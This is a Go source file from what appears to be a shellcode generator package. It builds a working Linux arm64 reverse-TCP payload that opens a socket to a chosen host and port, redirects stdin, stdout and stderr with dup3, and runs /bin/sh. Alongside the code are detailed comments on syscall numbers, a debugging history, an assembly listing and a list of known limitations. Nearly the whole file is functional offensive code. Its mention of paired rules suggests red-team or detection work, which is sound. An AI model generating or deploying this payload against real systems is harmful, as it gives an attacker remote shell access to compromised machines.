package scgen

import "fmt"

// Linux arm64 syscalls for the reverse-TCP stub.
//
// THERE IS NO dup2 ON arm64 LINUX. The generic syscall table that AArch64 uses
// dropped the legacy duplicates, so the only option is dup3(oldfd, newfd,
// flags) with flags = 0 — three arguments where every other platform here uses
// two. A stub ported from amd64 by renumbering would call dup3 with whatever
// happened to be in x2 and either fail with EINVAL or set O_CLOEXEC on the
// descriptor it just installed, which closes the shell's stdio on exec.
//
// And the numbers are different again: socket is 41 on amd64 and 198 here,
// connect 42 and 203, execve 59 and 221, exit 60 and 93. Linux numbers syscalls
// per architecture; nothing about this file is a parameter of the amd64 one.
const (
	linuxARM64SysDup3    = 24
	linuxARM64SysSocket  = 198
	linuxARM64SysConnect = 203
)

// Instruction indices for the arm64 Linux reverse-TCP stub. Constants with an
// assertion rather than hand-counted byte offsets, because an ADR displacement
// is relative to the ADR itself and getting it wrong executes a sockaddr.
const (
	lRevIdxADRSockaddr = 6
	lRevIdxADRPath     = 26
	lRevIdxCBNZ        = 10
	lRevIdxFail        = 33
	lRevInsCount       = 36
)

// linuxARM64ReverseTCP builds
//
//	fd = socket(AF_INET, SOCK_STREAM, 0)
//	connect(fd, &sockaddr_in, 16)              ; and CHECKS it
//	dup3(fd, 0, 0); dup3(fd, 1, 0); dup3(fd, 2, 0)
//	execve("/bin/sh", {"/bin/sh", NULL}, NULL)
//
// On Linux AArch64 the syscall number goes in x8 and the trap is plain SVC #0 —
// not x16 and SVC #0x80, which is Darwin's convention. Mixing the two is the
// other half of why a stub cannot be ported by changing constants.
func linuxARM64ReverseTCP(host string, port int) (Result, error) {
	sa, err := sockaddrIn(false, host, port)
	if err != nil {
		return Result{}, err
	}
	path := []byte("/bin/sh\x00")

	codeLen := lRevInsCount * 4
	offSA := codeLen
	offPath := offSA + len(sa)

	const (
		rA0  = 0  // x0: arg 1 / return value
		rA1  = 1  // x1: arg 2
		rA2  = 2  // x2: arg 3
		rFD  = 19 // x19: the socket fd, parked across syscalls that clobber x0
		rSys = 8  // x8: syscall number on Linux AArch64 (NOT x16)
	)

	ins := []uint32{
		// 0-5: fd = socket(AF_INET, SOCK_STREAM, 0)
		movzImm(rA0, 2),
		movzImm(rA1, 1),
		movzImm(rA2, 0),
		movzImm(rSys, linuxARM64SysSocket),
		svcImm(0),
		movRegReg(rFD, rA0),

		// 6-9: connect(fd, &sockaddr_in, 16). x0 already holds fd.
		adr(rA1, int32(offSA-lRevIdxADRSockaddr*4)),
		movzImm(rA2, 16),
		movzImm(rSys, linuxARM64SysConnect),
		svcImm(0),

		// 10: check it. A failing syscall returns a negative value in x0;
		// connect() returns 0 on success.
		cbnzX(rA0, int32((lRevIdxFail-lRevIdxCBNZ)*4)),

		// 11-25: dup3(fd, N, 0) three times.
		//
		// x2 = flags MUST BE SET, and this is where the first version of this
		// stub was wrong: after connect() x2 still held 16, the addrlen, so the
		// call was dup3(fd, 0, 16) and the kernel answered EINVAL because the
		// only legal flag is O_CLOEXEC. The connection was established and no
		// shell ever arrived — which looks exactly like a network problem and
		// is not one. The comment here claimed the flag was set while the code
		// did not set it; the container test found it, nothing else could have.
		movRegReg(rA0, rFD), movzImm(rA1, 0), movzImm(rA2, 0), movzImm(rSys, linuxARM64SysDup3), svcImm(0),
		movRegReg(rA0, rFD), movzImm(rA1, 1), movzImm(rA2, 0), movzImm(rSys, linuxARM64SysDup3), svcImm(0),
		movRegReg(rA0, rFD), movzImm(rA1, 2), movzImm(rA2, 0), movzImm(rSys, linuxARM64SysDup3), svcImm(0),

		// 26-32: execve("/bin/sh", {path, NULL}, NULL)
		adr(rA0, int32(offPath-lRevIdxADRPath*4)),
		subSPImm(16),
		stpSP(rA0, regXZR, 0),
		movFromSP(rA1),
		movzImm(rA2, 0),
		movzImm(rSys, linuxARM64SysExecve),
		svcImm(0),

		// 33-35: the failure path; the CBNZ above branches here.
		movzImm(rA0, 1),
		movzImm(rSys, linuxARM64SysExit),
		svcImm(0),
	}

	if len(ins) != lRevInsCount {
		return Result{}, fmt.Errorf("scgen: %d instructions but the data offsets were computed "+
			"for %d", len(ins), lRevInsCount)
	}
	for idx, what := range map[int]string{lRevIdxADRSockaddr: "sockaddr", lRevIdxADRPath: "path"} {
		if ins[idx]&0x9F000000 != 0x10000000 {
			return Result{}, fmt.Errorf("scgen: instruction %d is not the ADR for the %s", idx, what)
		}
	}
	if ins[lRevIdxCBNZ]&0xFF000000 != 0xB5000000 {
		return Result{}, fmt.Errorf("scgen: instruction %d is not the CBNZ checking connect()",
			lRevIdxCBNZ)
	}
	if ins[lRevIdxFail] != movzImm(rA0, 1) {
		return Result{}, fmt.Errorf("scgen: instruction %d is not the start of the exit path, "+
			"so the CBNZ at %d branches somewhere else", lRevIdxFail, lRevIdxCBNZ)
	}
	// x2 must be zero before every dup3, or flags is whatever was left behind.
	// The dup3 numbers AND their flags argument. The flags check is here
	// because its absence was a real bug: x2 still held connect()'s addrlen.
	for _, i := range []int{14, 19, 24} {
		if ins[i] != movzImm(rSys, linuxARM64SysDup3) {
			return Result{}, fmt.Errorf("scgen: instruction %d is not the dup3 syscall number", i)
		}
		if ins[i-1] != movzImm(rA2, 0) {
			return Result{}, fmt.Errorf("scgen: instruction %d does not zero x2 before dup3; "+
				"flags would be whatever connect() left there (16), and the kernel answers "+
				"EINVAL", i-1)
		}
	}

	out := append([]byte{}, emit(nil, ins...)...)
	out = append(out, sa...)
	out = append(out, path...)

	listing := []string{
		"mov  x0, #2             ; AF_INET",
		"mov  x1, #1             ; SOCK_STREAM",
		"mov  x2, #0",
		fmt.Sprintf("mov  x8, #%d          ; SYS_socket (x8, not x16 — this is Linux)", linuxARM64SysSocket),
		"svc  #0                 ; and SVC #0, not #0x80",
		"mov  x19, x0            ; park the fd",
		fmt.Sprintf("adr  x1, +%d           ; &sockaddr_in", offSA),
		"mov  x2, #16",
		fmt.Sprintf("mov  x8, #%d          ; SYS_connect", linuxARM64SysConnect),
		"svc  #0",
		fmt.Sprintf("cbnz x0, +%d            ; connect() failed → exit, no shell",
			(lRevIdxFail-lRevIdxCBNZ)*4),
		fmt.Sprintf("mov x0,x19 ; mov x1,#0 ; mov x8,#%d ; svc  ; dup3(fd, 0, 0)", linuxARM64SysDup3),
		fmt.Sprintf("mov x0,x19 ; mov x1,#1 ; mov x8,#%d ; svc  ; dup3(fd, 1, 0)", linuxARM64SysDup3),
		fmt.Sprintf("mov x0,x19 ; mov x1,#2 ; mov x8,#%d ; svc  ; dup3(fd, 2, 0)", linuxARM64SysDup3),
		fmt.Sprintf("adr  x0, +%d           ; \"/bin/sh\"", offPath),
		"sub  sp, sp, #16",
		"stp  x0, xzr, [sp]      ; argv = {path, NULL}",
		"mov  x1, sp",
		"mov  x2, #0             ; envp = NULL",
		fmt.Sprintf("mov  x8, #%d          ; SYS_execve", linuxARM64SysExecve),
		"svc  #0",
		"mov  x0, #1             ; only reached on failure",
		fmt.Sprintf("mov  x8, #%d           ; SYS_exit", linuxARM64SysExit),
		"svc  #0",
		fmt.Sprintf("+%d: sockaddr_in for %s:%d  (% x)", offSA, host, port, sa),
		fmt.Sprintf("+%d: \"/bin/sh\"", offPath),
	}

	return Result{
		Code:    out,
		Listing: listing,
		RestGaps: []string{
			"ONE CONNECT, NO RETRY. connect()'s return value IS checked, so with nothing " +
				"listening the payload exits 1 without spawning a shell — tested. No sleep, no " +
				"retry, no jitter.",
			"CLEARTEXT. A raw shell on a socket: no TLS, no encryption, no authentication of " +
				"the listener.",
			"THE LISTENER ADDRESS IS IN THE BYTES — four bytes of IPv4 and two of port in " +
				"network order. Recovering the artefact recovers the infrastructure.",
			"IPv4 ONLY. AF_INET6 needs a 28-byte sockaddr_in6 and a different socket() family.",
			"dup3, NOT dup2, BECAUSE arm64 LINUX HAS NO dup2. The generic syscall table dropped " +
				"the legacy duplicates. The third argument is flags and is set to 0 explicitly: a " +
				"stray O_CLOEXEC would close the shell's stdio at exec, which looks exactly like " +
				"a network failure. And the numbers differ from amd64 throughout (socket 198 vs " +
				"41), with the number in x8 and the trap SVC #0 rather than x16 and SVC #0x80.",
			"IT SPAWNS A SHELL WITH STDIO ON A SOCKET — a fresh process, an outbound connection " +
				"and /bin/sh with no arguments. See the paired rules.",
			"NO NULL-FREE FORM. The sockaddr and the MOVZ immediates contain zero bytes by " +
				"construction. Bad bytes are REPORTED, never removed.",
			"NO FORK. execve replaces the calling process.",
		},
	}, nil
}
